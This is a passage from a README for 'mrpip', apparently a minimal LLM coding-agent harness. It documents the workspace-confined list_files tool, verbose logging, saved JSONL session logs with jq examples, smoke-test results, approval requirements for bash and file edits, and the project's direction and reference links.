This is a path-lookup boundary, **not a filesystem snapshot or OS sandbox**.
The pinned workspace remains the same directory if renamed/replaced; context
path changes do not retarget it. Concurrent writes can change returned content;
renaming an already-open file cannot revoke that descriptor. Hard links and
mounted files already reachable inside the workspace are readable. The host's
mount namespace, `/proc`, and process fd table are trusted. Choose a workspace
that contains only files you authorize sending to the inference endpoint.

### `list_files` boundary

`list_files::register_list_files(registry, workspace)` reuses `read_file`'s shared
pinned Linux `openat2` policy in `src/workspace.rs`, including ancestor-symlink
rejection and fail-closed behavior. Listing is read-only and needs no confirmation.
The optional `path` defaults to `.` (workspace root). Other paths follow the same
strict relative-path rules as `read_file`: no absolute paths, empty paths,
`.`/`..` segments, doubled separators, or trailing separators. The selected path
must be an accessible directory, never a symlink.

Success returns `{"entries":[...],"truncated":false}`. Entries are relative to the
**workspace root**, even for a subdirectory selection. The selected directory itself
is omitted; descendants include empty directories with trailing `/`, hidden files,
and regular files, sorted lexicographically. To keep root listings useful in built
projects, `.git/`, `target/`, `node_modules/`, and `.venv/` are listed but their
descendants are omitted at any depth. Explicitly select one as `path` to inspect it
under the same limits. Other hidden directories remain recursive. This fixed
exclusion rule is not gitignore support and does not grant extra authority.
Symlinks (including internal, dangling, and cyclic links) and special files are
skipped, never followed. Names must be UTF-8;
unreadable directories, invalid names, or concurrent lookup failures return sanitized
recoverable errors with **no partial entries** or external/resolved names.

Work is bounded to **4,096 scanned entries** across all visited directories,
including skipped symlinks/special files (but not unvisited artifact descendants),
and **65,536 serialized output bytes**
(including JSON escaping). Exceeding either limit returns an error with no entries;
select a smaller subdirectory. There is **no silent truncation or arbitrary
filesystem-order prefix**. Iterative traversal avoids stack recursion. Blocking IO
runs off the async executor, checks cancellation between entries/directories, and
is awaited before returning a read-only interruption with no listing. Stalled
kernel filesystem IO still cannot be guaranteed to stop promptly. As with reads,
this is not a snapshot: pinned descriptors survive rename, concurrent directory
changes may cause errors or different results, and mount namespace/fd-table trust
and the existing mount/hard-link caveats remain unchanged.

Run the synthetic-only actual-binary list-then-read smoke (consumes provider quota):

```sh
cargo build --locked
python3 scripts/smoke_list_files.py --live
```

The random nested file path and file-only marker are both withheld from the prompt.
The model must discover the path through listing before it can read the marker;
a second turn checks recall. The harness uses only a disposable synthetic workspace,
checks exact replies and synthetic path/count-only stderr events, exit/timeout,
removes the workspace, and never prints captured provider diagnostics.
Offline mocks separately inspect native list/read
call-ID pairing, reasoning replay, and subsequent-turn history. Verified on
2026-10-30 with the actual binary at `eaa184d`, and repeated after the #33
artifact-directory fix at `86a6401`: hidden-path discovery, exact file-only marker
return, second-turn recall, and clean EOF all passed. Repeated at `95f5704` after
the #32 display change, additionally requiring exact list/read invocation paths
and entry/byte counts on stderr with no file contents in diagnostics. Both live
read-only smokes passed; no repository/private files were used. Intermediate text,
error/interruption privacy, and output-before-execution ordering are verified by
offline tests, not these exact-marker live prompts. This does not test shell
descendants, mutation, or real permission UI.

### `--verbose` (#19)

`--verbose` is an explicit opt-in that adds the raw, unredacted data to the display above. Each
inference request logs its history length, and each reply logs its `status`,
token usage and item count. Every tool call's raw arguments and full outcome are
logged as one JSON line (`verbose: tool input …` / `verbose: tool output …`).
That means bash commands and output, file contents, edit text and search results
**are printed** to stderr. Control characters show as `�`. The normal `tool:` and
`result:` lines still appear.

The harness does not include the configured API key or auth headers in its
diagnostics. `bash` and `code_search` run without `MRPIP_API_KEY` in their
environment. This is not credential isolation or secret filtering: an approved
shell command can still read credentials from accessible files or other sources,
and verbose output prints whatever a tool reads or returns.

### Saved sessions (#41)

Every session is written live to `~/.mrpip/sessions/<id>.jsonl`, where the id is
the UTC start time plus the process id (`20261106-115045-1e721f`). Each event is
appended as one JSON line the moment it happens, so a crash or Ctrl-C still
leaves a complete log up to that point. On exit, mrpip prints
`session saved: mrpip --resume <id>`.

**The logs hold conversation and tool data**: your messages, file contents,
command output, edit text and search results. They do not store the system prompt
or loaded project instructions; resume uses the instructions loaded at startup.
The configured API key and auth headers are not included in log metadata (a test
checks this), but secrets present in messages or tool data are not filtered.
The folder is created `0700` and each file `0600`; mrpip refuses to use a sessions folder other users can access. Set
`sessions = off` (or `MRPIP_SESSIONS=off`) to save nothing.

Every line has `ts` (Unix milliseconds) and `type`:

| `type` | Fields |
|---|---|
| `session_start`, `resume` | `version`, `api`, `base_url`, `model`, `max_tokens`, `tools`, `workspace` |
| `user` | `text` |
| `request` | `history_items` (pair with the next `response` for latency) |
| `response` | `reply`: the full reply, with `id`, `model`, `status`, `usage` and `output` items |
| `assistant_text` | `text` shown between tool rounds |
| `tool_call` | `name`, `call_id`, `arguments` (raw JSON string) |
| `command` | `text`: the slash command as typed (#44); `/new` and `/resume` then switch to another file |
| `approval` | `action` shown at the prompt, `decision` (`approved`, `denied`, `cancelled`, `unavailable`) |
| `tool_result` | `name`, `call_id`, `outcome` (pair with its `tool_call` for duration) |
| `turn` | `status` (`ok`, `error`, `interrupted`, `cancelled`), `error`, and `items`: the history this turn committed, as Responses items |
| `compact` | `items`: the complete replacement history after successful `/compact` |
| `transcript` | `items`: a crew member's whole history when its delegation ends (#76) |

`request`, `response`, `assistant_text`, `tool_call`, `tool_result` and `transcript` lines also carry `agent`: `mrpip` or a crew member's name (#76).

`mrpip --resume <id>` (or `--resume last`) appends to the same file and replays
each `turn`'s committed `items` as history. A `compact` event replaces the
accumulated history with its `items`; later turns append to it. Failed or
cancelled turns may retain completed tool rounds, and those committed items are
replayed too, without re-executing the tools. The saved `api` must match: native
history is bound to one protocol. A session that used tools can't be resumed with `--no-tools`. The model may change.

For analysis, `jq` works directly:

```sh
cd ~/.mrpip/sessions
jq -c 'select(.type=="tool_result") | [.name, .outcome.status]' *.jsonl | sort | uniq -c
jq -s '[.[] | select(.type=="response") | .reply.usage.output_tokens] | add' 20261106-*.jsonl
```

### End-to-end smoke (#20)

On 2026-11-04, the actual binary at `ea46630` ran with `--tools` against the OpenCode router in a
disposable synthetic git repo, one task per tool. Every call showed up on stderr as
documented, and both prompts were approved with `y`:
1. `read_file` read a file and the model reported its value.
2. `bash` ran `git status --short` (exit 0).
3. `edit_file` replaced one line in a test file. The file on disk changed.
4. `code_search` found the file that defines a function.

Ctrl-D then exited cleanly. To repeat it, drive the binary through a pty, because
approvals ignore type-ahead and piped `y` lines are discarded.

### Safety at this milestone

Tools are on by default (`--no-tools` turns them off). File reads and searches are workspace-confined and unconfirmed.
Every `bash` command and every `edit_file` change needs your explicit `y`
([tool policy](../PLAN.md#planned-tools-and-safety-boundary)). `bash` is **not
sandboxed** beyond its working directory.

## Project direction

The starting point is [Geoffrey Huntley's workshop](https://ghuntley.com/agent/).
The design constraint is **an LLM in a loop with a few tools; about 300 lines;
no framework, nothing clever**. This is not a hard LOC cap: use the smallest
implementation that meets the approved behavior, safety requirements, and tests.
[PLAN.md](../PLAN.md) records the #29 option (b) decision alongside the unchanged
OpenCode-first tool target and workspace/confirmation/cancellation/history gates.
Add complexity only for a concrete need in the current milestone.

## Next up

The [firstmate](https://github.com/kunchenguid/firstmate) idea of a lead with workers on different models is now the crew (#76, see "The crew"). Later: parallel workers in worktrees, and user-defined roles.

## Helpful repos for later

- [system-prompts-and-models-of-ai-tools](https://github.com/x1xhlol/system-prompts-and-models-of-ai-tools): a large collection of system prompts, internal tool definitions and model details from AI products such as Cursor, Windsurf, Devin, Claude Code, v0, Lovable, Manus and Perplexity. Useful as a reference for how real harnesses word their prompts and define their tools.
- [how-to-build-a-coding-agent](https://github.com/ghuntley/how-to-build-a-coding-agent): ghuntley's hands-on workshop that goes with the article. It's written in Go and builds the agent step by step, one file per capability: chat, read file, list files, bash, edit and code search. Good for the overall shape, but as noted above, we won't follow it line by line.
